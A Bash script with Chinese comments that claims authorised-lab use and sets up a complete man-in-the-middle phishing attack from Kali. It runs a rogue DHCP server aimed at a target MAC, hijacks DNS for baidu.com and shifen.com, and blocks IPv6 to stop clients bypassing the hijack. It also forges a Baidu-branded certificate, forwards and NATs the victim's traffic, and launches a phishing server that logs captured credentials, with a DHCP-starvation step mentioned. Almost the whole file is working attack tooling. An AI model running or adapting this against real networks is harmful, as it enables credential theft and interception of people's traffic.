#!/usr/bin/env bash
#
# 授权实验用：在 Kali 上启动伪造 DHCP + DNS 劫持 + 钓鱼 Web。
# 用法: sudo ./setup.sh
# 试运行(只生成配置并做语法检查，不启动服务): ./setup.sh --dry-run
#
set -euo pipefail

LAB_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
IFACE="${IFACE:-$(ip route show default 2>/dev/null | awk '{print $5; exit}')}"
IFACE="${IFACE:-eth0}"
TARGET_MAC="${TARGET_MAC:-00:0c:29:fd:4e:8f}"
TARGET_IP="${TARGET_IP:-192.168.80.60}"
POOL_START="${POOL_START:-192.168.80.60}"
POOL_END="${POOL_END:-192.168.80.99}"
UPSTREAM_DNS_1="${UPSTREAM_DNS_1:-114.114.114.114}"
UPSTREAM_DNS_2="${UPSTREAM_DNS_2:-223.5.5.5}"
PHISH_DOMAIN="${PHISH_DOMAIN:-baidu.com}"
# www.baidu.com 的 CNAME 目标是 www.a.shifen.com；劫持该域可防止客户端
# 顺着 AAAA/CNAME 链拿到真实地址。多个域用空格分隔，可留空。
# 使用 - 而不是 :-：允许通过 EXTRA_SPOOF_DOMAINS= 显式清空
EXTRA_SPOOF_DOMAINS="${EXTRA_SPOOF_DOMAINS-shifen.com}"
KALI_USER="${KALI_USER:-kali}"

DRY_RUN=0
if [[ "${1:-}" == "--dry-run" ]]; then
  DRY_RUN=1
fi

if [[ $EUID -ne 0 && $DRY_RUN -eq 0 ]]; then
  echo "请用 sudo 运行: sudo $0" >&2
  exit 1
fi

CIDR="$(ip -4 -o addr show dev "$IFACE" 2>/dev/null | awk '{print $4}' | head -n1 || true)"
if [[ -z "$CIDR" ]]; then
  echo "无法获取 $IFACE 的 IPv4 地址，请用 IFACE=... 指定接口" >&2
  exit 1
fi
KALI_IP="${KALI_IP:-${CIDR%%/*}}"
SUBNET="$(python3 -c 'import ipaddress,sys; print(ipaddress.ip_interface(sys.argv[1]).network)' "$CIDR")"
# 下发给目标的默认网关：
#   默认 = Kali，做完整网关 MITM（需要 ip_forward + NAT + FORWARD 规则）
#   设为真实网关（如 192.168.80.2）则只劫持 DNS，目标出网不经过 Kali
DHCP_GATEWAY="${DHCP_GATEWAY:-$KALI_IP}"

mkdir -p "$LAB_DIR/logs" "$LAB_DIR/run" "$LAB_DIR/certs" "$LAB_DIR/phishing"

# 生成 dnsmasq 配置
CONF="$LAB_DIR/run/dnsmasq.conf"
EXTRA_DNS_LINES=""
for d in $EXTRA_SPOOF_DOMAINS; do
  EXTRA_DNS_LINES+="address=/$d/$KALI_IP"$'\n'
done
cat > "$CONF" <<EOF
# 自动生成于 $(date '+%F %T')
interface=$IFACE
bind-dynamic
user=$KALI_USER
group=$KALI_USER
pid-file=$LAB_DIR/run/dnsmasq.pid
dhcp-leasefile=$LAB_DIR/logs/dnsmasq.leases

# --- 伪造 DHCP ---
# 只服务 dhcp-host 中登记的目标 MAC，其他客户端一律忽略
# no-ping: 跳过分配前的地址占用探测，OFFER 立即返回，抢答 VMware DHCP 更快
dhcp-authoritative
no-ping
dhcp-host=$TARGET_MAC,$TARGET_IP
dhcp-ignore=tag:!known
dhcp-range=$POOL_START,$POOL_END,255.255.255.0,10m
# 网关（默认 Kali，可配置为真实网关做 DNS-only 劫持）与 DNS（Kali）
dhcp-option=3,$DHCP_GATEWAY
dhcp-option=6,$KALI_IP
log-dhcp

# --- DNS 劫持 ---
no-resolv
server=$UPSTREAM_DNS_1
server=$UPSTREAM_DNS_2
# local=: 该域只从本地数据回答，避免 AAAA 查询被转发后返回 CNAME 链
local=/$PHISH_DOMAIN/
address=/$PHISH_DOMAIN/$KALI_IP
address=/www.$PHISH_DOMAIN/$KALI_IP
$EXTRA_DNS_LINES
# 过滤 AAAA，避免目标走 IPv6 绕过劫持
filter-AAAA
log-queries
log-facility=$LAB_DIR/logs/dnsmasq.log
EOF

echo "[+] 配置: $CONF"
echo "    接口=$IFACE  Kali=$KALI_IP  网段=$SUBNET"
echo "    目标MAC=$TARGET_MAC  分配IP=$TARGET_IP  钓鱼域名=$PHISH_DOMAIN"
echo "    下发网关=$DHCP_GATEWAY  DNS=$KALI_IP"
echo "    额外劫持域=${EXTRA_SPOOF_DOMAINS:-无}"

if ! dnsmasq --test --conf-file="$CONF"; then
  echo "[!] dnsmasq 配置语法检查失败" >&2
  exit 1
fi

if [[ $DRY_RUN -eq 1 ]]; then
  echo "[+] dry-run 完成（未启动任何服务）"
  exit 0
fi

# ---------- 以下需要 root ----------

# 1. 准备日志/证书
chown -R "$KALI_USER:$KALI_USER" "$LAB_DIR/logs" "$LAB_DIR/run" 2>/dev/null || true
touch "$LAB_DIR/logs/dnsmasq.log" "$LAB_DIR/logs/access.log" \
      "$LAB_DIR/logs/credentials.log" "$LAB_DIR/logs/server.log"
chown "$KALI_USER:$KALI_USER" "$LAB_DIR/logs/"*.log 2>/dev/null || true
chmod 0644 "$LAB_DIR/logs/"*.log

if [[ ! -f "$LAB_DIR/certs/cert.pem" || ! -f "$LAB_DIR/certs/key.pem" ]]; then
  echo "[+] 生成自签名证书 CN=www.baidu.com ..."
  openssl req -x509 -newkey rsa:2048 -nodes -days 2 \
    -keyout "$LAB_DIR/certs/key.pem" -out "$LAB_DIR/certs/cert.pem" \
    -subj "/C=CN/ST=Beijing/L=Beijing/O=Baidu/CN=www.$PHISH_DOMAIN" \
    -addext "subjectAltName=DNS:www.$PHISH_DOMAIN,DNS:$PHISH_DOMAIN,DNS:*.$PHISH_DOMAIN" \
    >/dev/null 2>&1
fi
chown -R "$KALI_USER:$KALI_USER" "$LAB_DIR/certs"
chmod 600 "$LAB_DIR/certs/key.pem"

# 2. 停止旧实例
pkill -f "$LAB_DIR/phish_server.py" 2>/dev/null || true
if [[ -f "$LAB_DIR/run/dnsmasq.pid" ]]; then
  kill "$(cat "$LAB_DIR/run/dnsmasq.pid")" 2>/dev/null || true
fi
systemctl stop dnsmasq 2>/dev/null || true
pkill -x dnsmasq 2>/dev/null || true
sleep 0.4

# 3. 端口检查
if ss -uln 2>/dev/null | grep -qE ':53[[:space:]]'; then
  echo "[!] UDP 53 已被占用:" >&2
  ss -ulnp 2>/dev/null | grep -E ':53[[:space:]]' >&2 || true
  exit 1
fi
for port in 80 443; do
  if ss -tln 2>/dev/null | grep -qE ":$port[[:space:]]"; then
    echo "[!] TCP $port 已被占用:" >&2
    ss -tlnp 2>/dev/null | grep -E ":$port[[:space:]]" >&2 || true
    exit 1
  fi
done

# 4. 开启转发 + NAT（幂等）
cat /proc/sys/net/ipv4/ip_forward > "$LAB_DIR/run/ip_forward.orig" 2>/dev/null || true
sysctl -w net.ipv4.ip_forward=1 >/dev/null
if ! iptables -t nat -C POSTROUTING -s "$SUBNET" -o "$IFACE" -j MASQUERADE 2>/dev/null; then
  iptables -t nat -A POSTROUTING -s "$SUBNET" -o "$IFACE" -j MASQUERADE
fi
# 三条 FORWARD 规则缺一不可：
#   1) 已建立连接的返回流量（公网 -> 目标）；
#   2) 本网段发出的流量（目标 -> 公网）；
#   3) 回到本网段的流量（公网 -> 目标，显式兜底）。
# 只放行 (2) 时，DNS/同网段钓鱼页正常，但外网页面打不开。
if ! iptables -C FORWARD -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT 2>/dev/null; then
  iptables -I FORWARD 1 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT
fi
if ! iptables -C FORWARD -i "$IFACE" -o "$IFACE" -s "$SUBNET" -j ACCEPT 2>/dev/null; then
  iptables -I FORWARD 1 -i "$IFACE" -o "$IFACE" -s "$SUBNET" -j ACCEPT
fi
if ! iptables -C FORWARD -i "$IFACE" -o "$IFACE" -d "$SUBNET" -j ACCEPT 2>/dev/null; then
  iptables -I FORWARD 1 -i "$IFACE" -o "$IFACE" -d "$SUBNET" -j ACCEPT
fi
if command -v ufw >/dev/null 2>&1 && ufw status 2>/dev/null | grep -q "Status: active"; then
  ufw allow 53/udp >/dev/null 2>&1 || true
  ufw allow 53/tcp >/dev/null 2>&1 || true
  ufw allow 67/udp >/dev/null 2>&1 || true
  ufw allow 80/tcp >/dev/null 2>&1 || true
  ufw allow 443/tcp >/dev/null 2>&1 || true
fi

# 5. 启动 dnsmasq
echo "[+] 启动 dnsmasq ..."
if ! dnsmasq --conf-file="$CONF"; then
  echo "[!] dnsmasq 启动失败，查看 $LAB_DIR/logs/dnsmasq.log" >&2
  exit 1
fi
sleep 0.5
if ! kill -0 "$(cat "$LAB_DIR/run/dnsmasq.pid" 2>/dev/null)" 2>/dev/null; then
  echo "[!] dnsmasq 未存活，查看 $LAB_DIR/logs/dnsmasq.log" >&2
  tail -n 20 "$LAB_DIR/logs/dnsmasq.log" >&2 || true
  exit 1
fi

# 6. 启动钓鱼 Web
echo "[+] 启动钓鱼 Web ..."
nohup python3 "$LAB_DIR/phish_server.py" >> "$LAB_DIR/logs/server.log" 2>&1 &
echo $! > "$LAB_DIR/run/phish.pid"
sleep 0.6
if ! kill -0 "$(cat "$LAB_DIR/run/phish.pid")" 2>/dev/null; then
  echo "[!] 钓鱼 Web 未存活，查看 $LAB_DIR/logs/server.log" >&2
  tail -n 20 "$LAB_DIR/logs/server.log" >&2 || true
  exit 1
fi

echo
echo "================= 启动完成 ================="
echo "Kali 地址        : $KALI_IP"
echo "目标 Win10 MAC   : $TARGET_MAC"
echo "将分配给目标的 IP: $TARGET_IP"
echo "DNS 劫持         : *.$PHISH_DOMAIN -> $KALI_IP"
echo "钓鱼页面         : http://$KALI_IP/  (浏览器访问 http://www.$PHISH_DOMAIN)"
echo "凭据日志         : $LAB_DIR/logs/credentials.log"
echo
echo "下一步："
echo "  1) 若 VMware NAT 自带 DHCP 抢答，先在 Kali 运行:"
echo "       sudo $LAB_DIR/starve.sh"
echo "  2) 在 Win10 管理员 CMD 执行:"
echo "       ipconfig /release && ipconfig /renew && ipconfig /flushdns"
echo "       ipconfig /all        # 确认 DHCP/网关/DNS 均为 $KALI_IP"
echo "       ping www.$PHISH_DOMAIN   # 应解析到 $KALI_IP"
echo "  3) 浏览器打开 http://www.$PHISH_DOMAIN"
echo "  4) 状态: $LAB_DIR/status.sh    停止: sudo $LAB_DIR/teardown.sh"
echo "============================================"
